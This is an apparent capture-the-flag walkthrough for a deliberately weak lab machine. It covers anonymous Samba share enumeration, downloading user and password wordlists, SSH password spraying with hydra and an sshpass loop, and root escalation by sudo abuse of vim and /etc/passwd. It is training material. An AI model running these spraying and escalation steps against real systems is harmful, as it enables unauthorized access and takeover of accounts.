# Method 5: Samba Wordlist Attack (Intermediate - 25-40 min)

## 🎯 Overview
Exploit Samba guest access to obtain wordlists for password spraying.

## 🔑 Prerequisites
- Samba client tools
- Password cracking knowledge
- Brute force techniques

## 🛠️ Steps

### Step 1: Samba Enumeration
```bash
# Check for open shares
smbclient -L //<IP>/ -N

# Expected output:
# Sharename       Type      Comment
# ---------       ----      -------
# IPC$            IPC       IPC Service (Samba server)
# print$           Disk      Printers
# share            Disk      Shared files
```

### Step 2: Access Samba Share
```bash
smbclient //IP/share -N
# Guest access should work
```

### Step 3: Enumerate Share Contents
```bash
# List files in share
smb: \> ls
# Expected: users.txt, passwords.txt, nex_experience.jpg
```

### Step 4: Download Wordlists
```bash
# Method A: Interactive
smb: \> get users.txt
smb: \> get passwords.txt
smb: \> get nex_experience.jpg
smb: \> quit

# Method B: Command line
smbclient //IP/share -N -c "get users.txt; get passwords.txt; quit"
```

### Step 5: Analyze Wordlists
```bash
# Check users.txt
cat users.txt
# Expected: nexus, maintenance, backup, service, temp, test, admin, root

# Check passwords.txt
cat passwords.txt
# Expected: nexuspass123, maint123, password, secret, hidden, stego, 123456, admin
```

### Step 6: Password Spraying
```bash
# Method A: Hydra
hydra -L users.txt -P passwords.txt ssh://<IP>
# Hydra will test combinations

# Method B: Manual attempts
for user in $(cat users.txt); do
    for pass in $(cat passwords.txt); do
        echo "Trying $user:$pass"
        sshpass -p "$pass" ssh -o ConnectTimeout=5 "$user@<IP" "exit" 2>/dev/null
        if [ $? -eq 0 ]; then
            echo "SUCCESS: $user:$pass"
            break 2
        fi
    done
done
```

### Step 7: Exploit Successful Credentials
```bash
# SSH with found credentials
ssh maintenance@<IP>
# Password: maint123

# Now proceed with sudo abuse (see Method 4)
sudo -l
sudo vim /etc/passwd
# Add root user or :!bash escape
```

## 📊 Success Rate
- **Difficulty**: Intermediate
- **Success Rate**: 75%
- **Time Required**: 25-40 minutes

## 💡 Tips
- Samba share has guest access enabled
- Wordlists contain common CTF passwords
- Try maintenance user first (most likely)
- Combine with sudo abuse for root access

## ⚠️ Notes
- Wordlists are intentionally weak for CTF purposes
- Password spraying can be detected/limited
- Combine with other methods for better success rate
- Samba logs may record access attempts
